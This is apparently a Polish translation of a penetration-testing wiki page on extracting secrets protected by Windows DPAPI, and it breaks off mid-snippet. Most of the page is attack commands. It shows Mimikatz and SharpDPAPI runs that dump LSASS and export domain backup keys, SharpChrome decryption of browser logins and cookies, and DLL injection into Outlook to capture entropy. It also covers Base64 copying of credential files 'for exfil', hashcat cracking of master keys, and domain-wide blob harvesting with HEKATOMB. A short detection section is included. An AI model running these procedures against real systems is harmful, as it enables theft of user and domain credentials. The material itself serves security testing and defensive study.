# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI — wyodrębnianie haseł

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Czym jest DPAPI

Interfejs API ochrony danych (DPAPI) jest wykorzystywany przede wszystkim w systemie operacyjnym Windows do **symetrycznego szyfrowania asymetrycznych kluczy prywatnych**, przy czym jako istotne źródło entropii wykorzystuje sekrety użytkownika lub systemu. Takie podejście upraszcza szyfrowanie dla programistów, umożliwiając im szyfrowanie danych za pomocą klucza utworzonego na podstawie sekretów logowania użytkownika lub — w przypadku szyfrowania systemowego — sekretów uwierzytelniających domeny systemu, co zwalnia programistów z konieczności samodzielnego zarządzania ochroną klucza szyfrującego.

Najczęściej DPAPI używa się za pośrednictwem funkcji **`CryptProtectData` i `CryptUnprotectData`** , które umożliwiają aplikacjom szyfrowanie i odszyfrowywanie danych z wykorzystaniem kontekstu zabezpieczeń aktualnie zalogowanego procesu. Domyślnie dane może odszyfrować tylko ten sam użytkownik lub kontekst systemowy, który je zaszyfrował.<sup>[[2]](#references)[[3]](#references)</sup>

Funkcje te przyjmują również opcjonalny **parametr entropii** , używany podczas szyfrowania i odszyfrowywania. Do odszyfrowania danych chronionych z użyciem opcjonalnej entropii wymagane jest podanie tej samej wartości entropii.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Generowanie kluczy użytkownika

DPAPI wyprowadza wartość przypisaną do użytkownika (często nazywaną **kluczem wstępnym**) z poświadczeń użytkownika. Dokładny sposób jej wyprowadzania zależy od konta i wersji systemu operacyjnego. Na przykład Impacket próbuje ścieżki HMAC-SHA1 opartej na skrócie SHA-1 hasła w kodowaniu UTF-16LE, innej ścieżki opartej na skrócie MD4/NT hasła oraz ścieżki wykorzystującej PBKDF2-SHA256 dla użytkowników chronionych (Protected Users). Dlatego narzędzia działające offline często mogą wyprowadzić wymagane dane zarówno z hasła w postaci jawnej, jak i z dostępnego skrótu NT.<sup>[[2]](#references)[[10]](#references)</sup>

Jest to szczególnie istotne, ponieważ jeśli atakujący zdobędzie skrót hasła użytkownika, może:

- **Odszyfrować dowolne dane zaszyfrowane za pomocą DPAPI** kluczem tego użytkownika, bez konieczności kontaktowania się z jakimkolwiek interfejsem API
- Spróbować **złamać hasło** offline, aby wygenerować prawidłowy klucz DPAPI

DPAPI utrzymuje jeden lub więcej **kluczy głównych** dla każdego użytkownika, zamiast tworzyć nowy klucz główny dla każdego chronionego bloku danych. Każdy klucz główny ma przypisany **GUID** (globalnie unikatowy identyfikator), a zaszyfrowany blok danych zawiera informację o tym, który klucz główny go chroni.<sup>[[2]](#references)</sup>

Klucze główne są przechowywane w katalogu **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , gdzie `{SID}` oznacza identyfikator zabezpieczeń użytkownika. Plik klucza głównego zawiera dane chronione **kluczem wstępnym** użytkownika oraz — w przypadku użytkowników domenowych — dane odzyskiwania chronione **zapasowym kluczem domeny**.<sup>[[2]](#references)</sup>

Należy pamiętać, że **klucz domeny używany do szyfrowania klucza głównego znajduje się na kontrolerach domeny i nigdy się nie zmienia**. Jeśli więc atakujący uzyska dostęp do kontrolera domeny, może pobrać zapasowy klucz domeny i odszyfrować klucze główne wszystkich użytkowników w domenie.<sup>[[2]](#references)</sup>

Zaszyfrowane bloki danych zawierają w nagłówkach **GUID klucza głównego** użytego do zaszyfrowania danych.

> [!TIP]
> Zaszyfrowane bloki DPAPI zaczynają się od **`01 00 00 00`**

Znajdowanie kluczy głównych:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Tak wygląda zestaw kluczy głównych użytkownika:

![Czym jest DPAPI — generowanie kluczy użytkownika: tak wygląda zbiór kluczy głównych użytkownika](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Generowanie kluczy komputera/systemu

Ten klucz służy komputerowi do szyfrowania danych. Opiera się na **sekrecie LSA DPAPI_SYSTEM**, czyli specjalnym kluczu dostępnym wyłącznie dla użytkownika SYSTEM. Klucz ten służy do szyfrowania danych, które muszą być dostępne dla samego systemu, takich jak poświadczenia komputera lub sekrety obejmujące cały system.<sup>[[2]](#references)</sup>

Pamiętaj, że te klucze **nie mają kopii zapasowej w domenie** , więc są dostępne tylko lokalnie:

- **Mimikatz** może uzyskać do niego dostęp, zrzucając sekrety LSA za pomocą polecenia: `mimikatz lsadump::secrets`
- Sekret jest przechowywany w rejestrze, więc administrator może **zmienić uprawnienia DACL, aby uzyskać do niego dostęp**. Ścieżka w rejestrze: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Możliwa jest również ekstrakcja offline z uli rejestru. Na przykład jako administrator na komputerze docelowym zapisz ule i wyeksportuj je:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Następnie na komputerze analitycznym odzyskaj sekret LSA DPAPI_SYSTEM z uli i użyj go do odszyfrowania obiektów blob DPAPI w zakresie komputera (na przykład poświadczeń aplikacji chronionych przez komputer lub profili Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Przykład DPAPI dotyczący Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Dane chronione przez DPAPI

Do danych osobistych chronionych przez DPAPI należą:

- Poświadczenia systemu Windows
- Hasła i dane autouzupełniania z Internet Explorera i Google Chrome
- Hasła do kont e-mail i wewnętrznych kont FTP używanych przez aplikacje takie jak Outlook i Poczta systemu Windows
- Hasła do folderów udostępnionych, zasobów, sieci bezprzewodowych i magazynu poświadczeń systemu Windows, w tym klucze szyfrujące
- Hasła do połączeń pulpitu zdalnego, .NET Passport oraz klucze prywatne używane do różnych celów związanych z szyfrowaniem i uwierzytelnianiem
- Hasła sieciowe zarządzane przez Menedżera poświadczeń oraz dane osobiste w aplikacjach używających CryptProtectData, takich jak Skype, MSN Messenger i inne
- Zaszyfrowane obiekty blob w rejestrze
- ...

Dane chronione przez system obejmują:
- Hasła do sieci Wi-Fi
- ...

Hasła zadań zaplanowanych to odrębna kwestia dotycząca sekretów LSA. Zadanie zarejestrowane przy użyciu [typu logowania Hasło](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) może przechowywać hasło umożliwiające odzyskanie dostępu do lokalnego administratora/SYSTEM; zadanie S4U lub używające tokenu interaktywnego nie potwierdza, że hasło zostało zapisane. Podmiot zabezpieczeń zadania i typ logowania są bardziej miarodajne niż sama nazwa użytkownika, w którego imieniu jest uruchamiane.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opcje pozyskiwania klucza głównego

- Jeśli użytkownik ma uprawnienia administratora domeny, może uzyskać dostęp do **zapasowego klucza domeny** , aby odszyfrować wszystkie klucze główne użytkowników w domenie:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Uprawnienia lokalnego administratora umożliwiają **dostęp do pamięci LSASS** w celu pozyskania kluczy głównych DPAPI wszystkich zalogowanych użytkowników oraz klucza SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Jeśli użytkownik ma uprawnienia lokalnego administratora, może uzyskać dostęp do **sekretu LSA DPAPI_SYSTEM** , aby odszyfrować klucze główne komputera:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Jeśli znane jest hasło użytkownika lub jego skrót NTLM, można **bezpośrednio odszyfrować klucze główne użytkownika**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Jeśli jesteś zalogowany jako ten użytkownik, możesz poprosić kontroler domeny o **zapasowy klucz do odszyfrowania kluczy głównych za pomocą RPC**. Jeśli masz uprawnienia lokalnego administratora, a użytkownik jest zalogowany, możesz w tym celu **ukraść jego token sesji** :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Wyświetlanie magazynu

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Uzyskiwanie dostępu do zaszyfrowanych danych DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Wyszukiwanie zaszyfrowanych danych DPAPI

Pliki typowo **chronione** dla użytkowników znajdują się w:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Sprawdź również ścieżki powyżej, zamieniając `\Roaming\` na `\Local\`.

Przykłady enumeracji:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) może wyszukiwać zaszyfrowane dane DPAPI w systemie plików, rejestrze i danych zakodowanych w B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Pamiętaj, że [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (z tego samego repozytorium) może służyć do odszyfrowywania wrażliwych danych, takich jak pliki cookie, przy użyciu DPAPI.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Szybkie przepisy dla Chromium/Edge/Electron (SharpChrome)

- Bieżący użytkownik, interaktywne odszyfrowywanie zapisanych loginów i plików cookie (działa nawet z plikami cookie Chrome 127+ chronionymi przez App-Bound, ponieważ dodatkowy klucz jest pobierany z Menedżera poświadczeń użytkownika, gdy narzędzie działa w kontekście tego użytkownika):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Analiza offline, gdy masz tylko pliki. Najpierw wyodrębnij klucz stanu AES z pliku „Local State” profilu, a następnie użyj go do odszyfrowania bazy danych plików cookie:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Analiza całej domeny/zdalna analiza wstępna, gdy masz zapasowy klucz domeny DPAPI (PVK) i uprawnienia administratora na hoście docelowym:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Jeśli masz klucz wstępny/klucz poświadczeń DPAPI użytkownika (z LSASS), możesz pominąć łamanie hasła i bezpośrednio odszyfrować dane profilu:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Uwagi
- Nowsze kompilacje Chrome/Edge mogą przechowywać niektóre pliki cookie przy użyciu szyfrowania „App-Bound”. Odszyfrowanie tych konkretnych plików cookie w trybie offline nie jest możliwe bez dodatkowego klucza App-Bound; uruchom SharpChrome w kontekście docelowego użytkownika, aby pobrać go automatycznie. Zobacz poniższy wpis na blogu o bezpieczeństwie Chrome.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Uzyskiwanie dostępu do kluczy i danych

- **Użyj SharpDPAPI** , aby pobrać poświadczenia z zaszyfrowanych przez DPAPI plików bieżącej sesji:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Uzyskaj informacje o poświadczeniach** , takie jak zaszyfrowane dane i guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Uzyskaj dostęp do kluczy głównych**:

Odszyfruj klucz główny użytkownika, żądając **domenowego klucza kopii zapasowej** za pomocą RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Narzędzie **SharpDPAPI** obsługuje również następujące argumenty do odszyfrowywania kluczy głównych (zwróć uwagę, że można użyć `/rpc`, aby pobrać domenowy klucz kopii zapasowej, `/password`, aby użyć hasła w postaci jawnego tekstu, lub `/pvk`, aby wskazać plik klucza prywatnego domeny DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Odszyfruj dane za pomocą klucza głównego**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Narzędzie **SharpDPAPI** obsługuje również następujące argumenty do odszyfrowywania `credentials|vaults|rdg|keepass|triage|blob|ps` (zwróć uwagę, że można użyć `/rpc`, aby pobrać domenowy klucz kopii zapasowej, `/password`, aby użyć hasła w postaci jawnego tekstu, `/pvk`, aby wskazać plik klucza prywatnego domeny DPAPI, `/unprotect`, aby użyć sesji bieżącego użytkownika...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Bezpośrednie użycie klucza wstępnego/klucza poświadczeń DPAPI (hasło nie jest potrzebne)

Jeśli możesz zrzucić LSASS, Mimikatz często udostępnia klucz DPAPI przypisany do danego logowania, którego można użyć do odszyfrowania kluczy głównych użytkownika bez znajomości hasła w postaci jawnego tekstu. Przekaż tę wartość bezpośrednio do narzędzia:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Odszyfruj dane za pomocą **sesji bieżącego użytkownika**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Odszyfrowywanie offline za pomocą Impacket dpapi.py

Jeśli znasz SID i hasło (lub skrót NT) użytkownika będącego ofiarą, możesz całkowicie offline odszyfrować klucze główne DPAPI i obiekty blob Menedżera poświadczeń za pomocą dpapi.py z Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Zidentyfikuj artefakty na dysku:
  - Obiekt(y) blob Menedżera poświadczeń: %APPDATA%\Microsoft\Credentials\<hex>
  - Pasujący klucz główny: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Jeśli narzędzia do przesyłania plików zawodzą, zakoduj pliki w Base64 na hoście i skopiuj wynik:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Odszyfruj klucz główny za pomocą SID użytkownika i jego hasła/skrótu:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Użyj odszyfrowanego klucza głównego, aby odszyfrować obiekt blob poświadczeń:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Ten proces często pozwala odzyskać poświadczenia domenowe zapisane przez aplikacje korzystające z Menedżera poświadczeń systemu Windows, w tym konta administracyjne (np. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Obsługa opcjonalnej entropii („entropii innej firmy”)

Niektóre aplikacje przekazują dodatkową wartość **entropii** do `CryptProtectData`. Bez tej wartości nie można odszyfrować obiektu blob, nawet jeśli znany jest prawidłowy klucz główny. Uzyskanie entropii jest zatem niezbędne przy próbie odzyskania poświadczeń chronionych w ten sposób (np. w programie Microsoft Outlook i niektórych klientach VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) to biblioteka DLL działająca w trybie użytkownika, która przechwytuje funkcje DPAPI wewnątrz procesu docelowego i w sposób przezroczysty zapisuje wszelką przekazaną entropię opcjonalną. Uruchomienie EntropyCapture w trybie **wstrzykiwania biblioteki DLL** w procesach takich jak `outlook.exe` lub `vpnclient.exe` powoduje utworzenie pliku mapującego każdy bufor entropii na wywołujący proces i obiekt blob. Przechwycone dane entropii można później przekazać do **SharpDPAPI** (`/entropy:`) lub **Mimikatz** (`/entropy:<file>`) w celu odszyfrowania danych.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Łamanie kluczy głównych offline (Hashcat i DPAPISnoop)

Microsoft wprowadził format klucza głównego **context 3** począwszy od Windows 10 v1607 (2016). Wersja `hashcat` 6.2.6 (grudzień 2023) dodała tryby haszowania **22100** (klucz główny DPAPI v1, kontekst ), **22101** (kontekst 1) i **22102** (kontekst 3), umożliwiające łamanie haseł użytkowników z użyciem akceleracji GPU bezpośrednio na podstawie pliku klucza głównego. Atakujący mogą więc przeprowadzać ataki słownikowe lub brute-force bez interakcji z systemem docelowym.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) automatyzuje ten proces:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Narzędzie może również analizować bloby Credential i Vault, odszyfrowywać je złamanymi kluczami oraz eksportować hasła w postaci jawnej.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Dostęp do danych innych maszyn

W narzędziach **SharpDPAPI i SharpChrome** można podać opcję **`/server:HOST`** , aby uzyskać dostęp do danych zdalnej maszyny. Oczywiście trzeba mieć do niej dostęp, a w poniższym przykładzie zakłada się, że **znany jest domenowy klucz szyfrujący kopię zapasową**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Połączenie z bazą danych serwera raportów SSRS

Na hoście SQL Server Reporting Services (SSRS) plik `RSReportServer.config` może zawierać zaszyfrowany `<Dsn>` dla bazy danych serwera raportów.<sup>[[15]](#references)</sup> SSRS chroni te ustawienia połączenia za pomocą **klucza lokalnego komputera**; poświadczenia zewnętrznych źródeł danych raportów są natomiast szyfrowane w bazie danych serwera raportów za pomocą jego klucza symetrycznego.<sup>[[14]](#references)</sup>

W opisywanym przypadku atakujący wyodrębnił wartość `Dsn` i podjął próbę odszyfrowania jej bajtów zdekodowanych z Base64 za pomocą `ProtectedData.Unprotect` i zakresu `LocalMachine`.<sup>[[13]](#references)</sup>

Mając dostęp do odczytu pliku konfiguracyjnego SSRS na maszynie, która go chroniła, znajdź rzeczywistą ścieżkę instancji i sprawdź wartość. Przykładowa ścieżka dotyczy SSRS 2017 i nowszych wersji; ochrona na poziomie maszyny nie wymaga kontekstu konta usługi SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Pusta lub nieobecna wartość `Dsn` nie daje tej metodzie niczego do odszyfrowania.<sup>[[15]](#references)</sup> Odszyfrowany ciąg połączenia **nie** musi zawierać hasło, którego można ponownie użyć: SSRS może korzystać z konta usługi, albo skonfigurowane konto domenowe może mieć osobne ustawienia `LogonUser`, `LogonDomain` i `LogonCred`.<sup>[[15]](#references)</sup> Samo skopiowanie zaszyfrowanej wartości na inną maszynę nie zapewnia jej klucza ochrony z hosta źródłowego.<sup>[[14]](#references)</sup>

Informacje o innych sposobach dostępu do SQL Server znajdziesz w artykule [testy penetracyjne MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Inne narzędzia

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) to narzędzie automatyzujące pobieranie wszystkich użytkowników i komputerów z katalogu LDAP oraz pozyskiwanie klucza zapasowego kontrolera domeny za pośrednictwem RPC. Skrypt ustala następnie adresy IP wszystkich komputerów i używa smbclient do połączenia się z każdym z nich, aby pobrać wszystkie bloby DPAPI wszystkich użytkowników i odszyfrować je za pomocą domenowego klucza zapasowego.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Listę komputerów wyodrębnioną z LDAP można wykorzystać do znalezienia każdej podsieci, nawet jeśli wcześniej o niej nie wiedziano !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) może automatycznie zrzucać sekrety chronione przez DPAPI. W wydaniu 2.x wprowadzono:<sup>[[9]](#references)</sup>

* Równoległe zbieranie plików blob z setek hostów
* Analiza kluczy głównych **kontekstu 3** i automatyczna integracja z łamaniem haseł w Hashcat
* Obsługa zaszyfrowanych plików cookie Chrome z ochroną „App-Bound” (zob. następna sekcja)
* Nowy tryb **`--snapshot`** do wielokrotnego odpytywania punktów końcowych i porównywania nowo utworzonych plików blob 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) to parser w języku C# plików kluczy głównych, poświadczeń i magazynu, który może generować formaty Hashcat/JtR oraz opcjonalnie automatycznie uruchamiać łamanie haseł. W pełni obsługuje formaty kluczy głównych maszyn i użytkowników do Windows 11 24H1 włącznie.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Typowe wykrycia

- Dostęp do plików w katalogach `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` i innych katalogach związanych z DPAPI.
    - Zwłaszcza z udziału sieciowego, takiego jak **C$** lub **ADMIN$**.
- Użycie narzędzi **Mimikatz**, **SharpDPAPI** lub podobnych w celu uzyskania dostępu do pamięci LSASS albo zrzucenia kluczy głównych.
- Zdarzenie **4662**: *Wykonano operację na obiekcie* – można je skorelować z dostępem do obiektu **`BCKUPKEY`** .
- Zdarzenie **4673/4674** , gdy proces żąda uprawnienia *SeTrustedCredManAccessPrivilege* (Menedżer poświadczeń)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Luki w zabezpieczeniach i zmiany w ekosystemie w latach 2023–2025

* **CVE-2023-36004 – fałszowanie bezpiecznego kanału Windows DPAPI** (listopad 2023). Atakujący mający dostęp do sieci mógł nakłonić członka domeny do pobrania złośliwego klucza kopii zapasowej DPAPI, co umożliwiało odszyfrowanie kluczy głównych użytkowników. Poprawkę udostępniono w zbiorczej aktualizacji z listopada 2023 r. — administratorzy powinni zadbać o pełne zaktualizowanie kontrolerów domeny i stacji roboczych.<sup>[[4]](#references)</sup>
* **Szyfrowanie plików cookie „App-Bound” w Chrome 127** (lipiec 2024) zastąpiło dotychczasową ochronę opartą wyłącznie na DPAPI dodatkowym kluczem przechowywanym w **Menedżerze poświadczeń** użytkownika. Odszyfrowanie plików cookie w trybie offline wymaga teraz zarówno klucza głównego DPAPI, jak i **klucza aplikacji App-Bound opakowanego w GCM**. SharpChrome v2.3 i DonPAPI 2.x potrafią odzyskać dodatkowy klucz, gdy działają w kontekście użytkownika.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Studium przypadku: Zscaler Client Connector — niestandardowa entropia wyprowadzana z identyfikatora SID

Zscaler Client Connector przechowuje kilka plików konfiguracyjnych w katalogu `C:\ProgramData\Zscaler` (np. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Każdy plik jest szyfrowany za pomocą **DPAPI (zakres komputera)** , ale producent dostarcza **niestandardową entropię** , która jest *obliczana w czasie działania* , a nie przechowywana na dysku.<sup>[[1]](#references)</sup>

Entropia jest odtwarzana na podstawie dwóch elementów:

1. Zaszyta na stałe tajna wartość w bibliotece `ZSACredentialProvider.dll`.
2. **SID** konta Windows, do którego należy konfiguracja.

Algorytm zaimplementowany w bibliotece DLL jest równoważny z:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Ponieważ sekret jest osadzony w bibliotece DLL, którą można odczytać z dysku, **każdy lokalny atakujący z uprawnieniami SYSTEM może odtworzyć entropię dla dowolnego identyfikatora SID** i odszyfrować obiekty blob w trybie offline:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
